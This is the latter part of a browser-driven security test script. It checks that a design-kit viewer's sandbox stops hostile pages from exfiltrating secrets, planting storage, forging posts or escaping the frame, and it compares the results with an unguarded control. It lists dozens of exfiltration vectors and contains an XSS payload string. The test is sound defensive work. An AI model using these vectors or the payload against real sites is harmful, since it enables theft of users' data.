    con = http.client.HTTPConnection("127.0.0.1", server.port, timeout=5)
    con.request("POST", "/_allow", json.dumps({"page": HOSTILE, "host": host, "allow": True}), {"X-Design-Kit-Allow": "1"})
    return con.getresponse().status

NAMES = {
    "": "fetch post beacon xhr eventsource websocket ping image background poster video font stylesheet import script module prefetch frame blank object embed srcdoc data blob refresh worker dataworker shared form formpost base".split(),
    "self/": "href replace anchor open form meta".split(), "top/": "href replace anchor open form parent nested".split(), "click/": "open blank form top modified".split(),
}
EVERY = {kind + name for kind, names in NAMES.items() for name in names}
# the paths LOADS asks for: a nested document and a worker ask for several
LOADED = set(NAMES[""]) - {"base", "srcdoc", "data", "blob", "worker"} | {"base/x.png", "worker/fetch", "worker/import", "worker/socket"} | {"%s/%s" % (of, name) for of in ("srcdoc", "data", "blob") for name in ("fetch", "image", "self")}
INSIDE = {of: {"%s/%s" % (of, name) for name in ("fetch", "image", "websocket", "beacon", "script")} for of in ("svg", "xhtml", "direct-svg", "direct-xhtml")}
PATHS = LOADED.union({kind + name for kind in ("top/", "click/") for name in NAMES[kind]}, {"svg/self", "xhtml/self"}, *INSIDE.values())
HOSTED = "script style image font media fetch post beacon xhr eventsource websocket ping form formpost frame object worker self".split()
WAYS = (("store: ", 10, "what the control origin or the viewer holds"), ("read: ", 36, "another page, a picture or a route"))
STOPPED = "!!document.querySelector('.stopped')"
STRIPS = "[...document.querySelectorAll('#strips > *')].map((s) => s.textContent).join(' ')"
STATE = """(async () => [location.pathname, document.cookie.includes('planted'), Object.keys(localStorage).filter((k) => !k.startsWith('dk-store:') && !k.startsWith('dk-outbox:')).sort(), (await indexedDB.databases()).map((d) => d.name).sort(), document.documentElement.dataset.planted || null,
  document.querySelectorAll('img, body script:not([src="/_viewer.js"]), #strips a, #drawer a').length, document.querySelectorAll('iframe').length])()"""

def untouched(page):
    return ["/" + page, False, ["secret"], ["secret"], None, 0, 1]

# what Chrome does at times for a moment after a frame painted, here every run: the first clicks go to the viewer, not the frame
COVERED = "{ const c = document.createElement('div'); c.style.cssText = 'position: fixed; inset: 0; z-index: 2147483647; background: #fff8'; document.body.append(c); setTimeout(() => c.remove(), 800); }"
XSS = "<img src=x onerror=top.secret>"  # the page's X

def guarded(b):
    visit(b, URL["guarded"] + "/artifacts/victim.html").evaluate(SECRETS)
    before = tree("guarded")
    tab = visit(b, URL["guarded"] + "/_gallery", 1600)
    came(tab, "heard.filter(([what]) => what === 'end').length > 1")
    hear("guarded", tab, "gallery", None)
    eq("a page runs in its gallery thumbnail too", lambda: sorted({"fetch", "top/href", "self/href"} - tried("guarded", page="gallery")), [])
    for undone in (False, True):
        blind = ", frame.js undone" if undone else ""
        for page in (HOSTILE, HOLE):
            tab = attack(b, "guarded", page, "loads,stores,plants,reads,tokens,posts,runs,top", undone)
            eq("%s leaves the viewer and its origin as they were%s" % (page, blind), lambda: tab.evaluate(STATE), untouched(page))
        tab = attack(b, "guarded", HOSTILE, "forge", undone)
        eq("a pick the page forges shows a strip; one of a frame inside it, and every other message, does no more than a page may%s" % blind,
           lambda: [came(tab, STRIPS + ".includes('Artboard 1 picked')"), time.sleep(1.8), tab.evaluate("[%s.match(/Artboard 77|nested|javascript|victim/), location.search, location.hash]" % STRIPS) + [any("nested" in k for k in kept_state(HOSTILE))], tab.evaluate(STATE)][2:],
           [[None, "?g=forge" + ("&undone=1" if undone else ""), "#/9", False], untouched(HOSTILE)])
        eq("a forged action shows its strip with the payload as text; one from a frame inside the page, or out of form, shows none%s" % blind,
           lambda: [came(tab, STRIPS + ".includes('This page asks to send forged to the session')"), tab.evaluate("[document.querySelectorAll('#strips [data-kind=action]').length, document.querySelector('#strips [data-kind=action] pre').textContent.includes(%s), document.querySelectorAll('#strips [data-kind=action] pre *:not(span, bdi, code)').length, /send (big|nested)/.test(%s)]" % (json.dumps(XSS), STRIPS))][1],
           [1, True, 0, False])
        eq("a data message the page forges changes neither the Data panel nor the values its frame is handed%s" % blind,
           lambda: [tab.evaluate("[...document.querySelectorAll('#drawer .sources li')].map((li) => li.textContent)"), tab.frame().evaluate("Promise.all(['/_data', '/_data/forged'].map((u) => fetch(u).then((r) => r.status)))")],
           [["forged: not allowed"], [200, 404]])
        for name in NAMES["self/"]:
            for _ in range(3):  # the viewer can stop the page, its frame gone, before it hears the page say what it tries
                attack(b, "guarded", HOSTILE, "self-" + name, undone).wait(STOPPED, 0.5)
                if "self/" + name in tried("guarded", undone=undone, page=HOSTILE):
                    break
        tab = attack(b, "guarded", HOSTILE, "click", undone)
        def clicks():
            f = tab.frame()
            tab.evaluate(COVERED)
            tab.evaluate(browser_lib.check.SETTLE_JS)
            for name in NAMES["click/"]:
                tab.click(*f.reached("#" + name))
                came(tab, "heard.some(([what]) => what === 'try click/%s')" % name)
                time.sleep(0.1)
        eq("a plain click opens no tab and leaves the viewer%s" % blind, lambda: [opened(b, clicks), tab.evaluate("location.pathname")], [0, "/" + HOSTILE])
        hear("guarded", tab, HOSTILE, undone)
        eq("every vector was tried%s" % blind, lambda: sorted(EVERY - tried("guarded", undone=undone, page=HOSTILE)), [])
    for kind in ("svg", "xhtml"):
        tab = attack(b, "guarded", HOLE, "doc-" + kind, done=STOPPED + " && heard.some(([what]) => what === 'ran %s')" % kind)
        eq("an own-folder %s runs in the frame, in an opaque origin, and is stopped when it leaves" % kind, lambda: [got("guarded", "ran " + kind), tab.evaluate(STOPPED)], [{"null"}, True])
    for kind, ways, what in WAYS + (("token: ", 15, "what is under its own token and folder"),):
        eq("%d ways to %s, and none came back with the secret" % (ways, what), lambda: [len(tried("guarded", kind)), sorted(took("guarded", kind))], [ways, []])
    eq("a page reads its own folder's file, and is refused a service and a shared worker", lambda: [got("guarded", "token: its own file"), got("guarded", "plant: serviceworker") | got("guarded", "plant: sharedworker")], [{"200 OWN"}, {"refused SecurityError"}])
    for kind in ("svg", "xhtml"):
        tab = visit(b, URL["guarded"] + "/shots/evil." + kind)
        eq("the script of a directly opened %s does not run" % kind, lambda: [time.sleep(0.3), ran(b, tab)][1], False)
    tab = visit(b, LATER + "/other.html")
    eq("a page on another local origin cannot include a docroot script or image", lambda: tab.evaluate("take('%s')" % URL["guarded"]), ["error", 0, "error"])
    eq("70 ways of posting, and no post reached a write route", lambda: [len(tried("guarded", "post: ")), posted()], [70, []])
    eq("no post of the page reached /_state, /_data_allow or /_data_run, and GET /_data gave it nothing (criterion 21)",
       lambda: [m.pagedata.state_read(ROOTS["guarded"], HOSTILE)["items"].get("via-route"), os.path.exists(os.path.join(ROOTS["guarded"], ".state", m.pagedata.page_id("artifacts/victim.html") + ".json")),
                m.pagedata.approved(ROOTS["guarded"], HOSTILE), "forged" in m.pagedata.data_read(ROOTS["guarded"], HOSTILE), sorted(took("guarded", "read: data"))],
       [None, False, {"forged": False}, False, []])
    eq("no row and no file was written", lambda: sorted(p for p in set(tree("guarded").items()) ^ set(before.items()) if not p[0].startswith(".state" + os.sep) and p[0] != ".state.lock"), [])
    eq("the user approves a host for each kind of request", lambda: {approve(name + ".guarded.example") for name in HOSTED}, {200})
    came(attack(b, "guarded", HOSTILE, "hosted"), STOPPED)
    until(lambda: set(HOSTED[:5]) <= set(secure["guarded"].hosts()), what="the allowed host asked for %s" % (HOSTED[:5],))
    eq("an allowed host is asked for scripts, styles, images, fonts and media; connect, WebSocket, form, frame and navigation to it stay blocked",
       lambda: [time.sleep(0.5), len(tried("guarded", "hosted: ")), secure["guarded"].hosts()][1:], [len(HOSTED) - 1, sorted(HOSTED[:5])])

def residuals(b):
    """What is known to get out: measured, never failed on."""
    attack(b, "guarded", HOSTILE, "hints")
    time.sleep(1)
    print("NOTE: preconnect opened %d connections" % hinted.opened)
    print("NOTE: dns-prefetch opened %d connections; the lookup itself is not seen here" % looked.opened)
    print("NOTE: blocked navigations opened %d connections with no request" % sum(wire["guarded"].opened - len(wire["guarded"].requests()) for wire in (second, secure)))
    tab = attack(b, "guarded", HOSTILE, "click", True)
    f = tab.frame()
    for what, mods, button in (("ctrl+click", "Control", "left"), ("middle click", "", "middle"), ("alt+click", "Alt", "left"), ("shift+click", "Shift", "left")):
        was = len(clicked.requests())
        n = opened(b, lambda: (tab.click(*f.at("#link"), mods=mods, button=button), time.sleep(1)))
        print("NOTE: %s opened %d tabs, %d requests, on a link in a page that undid frame.js" % (what, n, len(clicked.requests()) - was))

def control(b):
    visit(b, framed("control", "/artifacts/victim.html")).evaluate(SECRETS)
    tab = attack(b, "control", HOSTILE, "loads,stores,plants,reads,posts,runs")
    for kind, ways, what in WAYS:
        eq("control: each of the %d ways to %s comes back with the secret" % (ways, what), lambda: [len(tried("control", kind)), sorted(tried("control", kind) - took("control", kind))], [ways, []])
    eq("control: the page plants a cookie, a key, a database and a word around it", lambda: tab.evaluate(STATE)[1:5], [True, ["planted", "secret"], ["planted", "secret"], "1"])
    eq("control: and has a service and a shared worker", lambda: [got("control", "plant: serviceworker", HOSTILE), got("control", "plant: sharedworker", HOSTILE)], [{"true"}, {"undefined"}])
    arrives(*LOADED)
    until(lambda: "nested.html" in rows("decisions.jsonl", "board"), what="a pick of nested.html in the control's decisions.jsonl")
    until(lambda: {"reply", "status", "action"} <= set(rows("notes.jsonl", "kind")), what="a reply, a status and an action in the control's notes.jsonl")
    until(lambda: "forged" in m.pagedata.data_read(ROOTS["control"], HOSTILE), what="a value of the control's forged source")
    eq("control: six ways of posting arrive at each write route", lambda: [route for route in ("/_decision", "/_note", "/_allow", "/_restore", "/_note_reply", "/_action", "/_state?own", "/_state?another", "/_data_allow", "/_data_run") if Control.posts.count(route) < 6], [])
    eq("control: and write a pick, a note, an approval, a reply with its status, an action, saved state for its own page and another, an Allow and a run of its command",
       lambda: [sorted(set(rows("decisions.jsonl", "board"))), set(rows("notes.jsonl", "text")) - {None}, m.isolate.read_allow(ROOTS["control"]), sorted(k for k in rows("notes.jsonl", "kind") if k in ("reply", "status", "action")),
                [m.pagedata.state_read(ROOTS["control"], p)["items"].get("via-route") for p in (HOSTILE, "artifacts/victim.html")], m.pagedata.approved(ROOTS["control"], HOSTILE), m.pagedata.data_read(ROOTS["control"], HOSTILE)["forged"].get("value")],
       [["forged.html", "nested.html"], {"SECRET note", "a root", "forged"}, ({HOSTILE: ["forged.example"]}, None), ["action", "reply", "status"], ["1", "1"], {"forged": True}, 1])
    until(lambda: len(m.versions.list_versions(os.path.join(ROOTS["control"], "artifacts"), "victim")["versions"]) > 1)
    eq("control: and restore version 1 once, however often it was posted", lambda: [(e["v"], e.get("from"), e.get("cid")) for e in json.load(open(os.path.join(ROOTS["control"], "artifacts", "victim.versions.json")))["versions"]], [(1, None, None), (2, 1, "c" * 16)])
    for kind in ("self/", "top/"):
        for name in NAMES[kind]:
            visit(b, framed("control", "/%s?g=%s" % (HOSTILE, kind.replace("/", "-") + name)))
            arrives(kind + name)
    for name in NAMES["click/"]:
        tab = attack(b, "control", HOSTILE, "click")
        x, y = tab.evaluate("(() => { const f = document.querySelector('iframe'), a = f.getBoundingClientRect(), r = f.contentDocument.querySelector('#%s').getBoundingClientRect(); return [a.left + r.left + r.width / 2, a.top + r.top + r.height / 2]; })()" % name)
        eq("control: a plain click opens %s: %s" % ("no tab" if name == "top" else "a tab", name), lambda: opened(b, lambda: (tab.click(x, y), arrives("click/" + name)), browser_lib.WAIT_S if name != "top" else 0), int(name != "top"))
    for kind in ("svg", "xhtml"):
        visit(b, framed("control", "/%s?g=doc-%s" % (HOLE, kind)))
        arrives(kind + "/self", *INSIDE[kind])
        tab = visit(b, URL["control"] + "/shots/evil." + kind)
        arrives(*INSIDE["direct-" + kind])
        eq("control: the script of a directly opened %s runs" % kind, lambda: ran(b, tab), True)
    tab = visit(b, LATER + "/other.html")
    eq("control: that page includes both", lambda: tab.evaluate("take('%s')" % URL["control"]), ["loaded", 1, "loaded"])
    attack(b, "control", HOSTILE, "hosted")
    eq("control: every kind of request reaches its host", lambda: [until(lambda: len(secure["control"].hosts()) == len(HOSTED)), secure["control"].hosts()][1], sorted(HOSTED))

URL = {}
for side in SIDES:
    docroot(side)
server = Server(ROOTS["guarded"])
server.start(first=KEPT)
try:
    URL.update(guarded=server.url, control=unguarded())
    LATER = unguarded()
    with browser_lib.browser(900) as b:
        for part in (guarded, residuals, control):
            try:
                part(b)
            except Exception as exc:
                print("%s: %s stopped: %r" % ("NOTE" if part is residuals else "FAIL", part.__name__, exc))
                bad.extend([] if part is residuals else [part.__name__])
finally:
    server.stop()
    Control.runner.stop_all()
selves = [name for name in NAMES["self/"] if "self/" + name in second["control"].paths()]
eq("control: every self navigation reaches the second server", selves, NAMES["self/"])
print("control self navigations: %d of 6" % len(selves))
eq("control: every other vector does", sorted(PATHS - second["control"].paths()), [])
eq("no request reaches the second server from a guarded page", second["guarded"].requests(), [])
print("guarded requests: %d" % len(second["guarded"].requests()))
sys.exit(1 if bad else 0)
PY
[ "$rc" != 4 ] || [ "${DESIGN_KIT_REQUIRE_BROWSER:-}" = 1 ] || { echo "PASS attack.test.sh (no browser: nothing ran)"; exit 0; }
[ "$rc" = 0 ] || { echo "FAIL: attack.test.sh (exit $rc)"; exit 1; }
echo "PASS attack.test.sh"
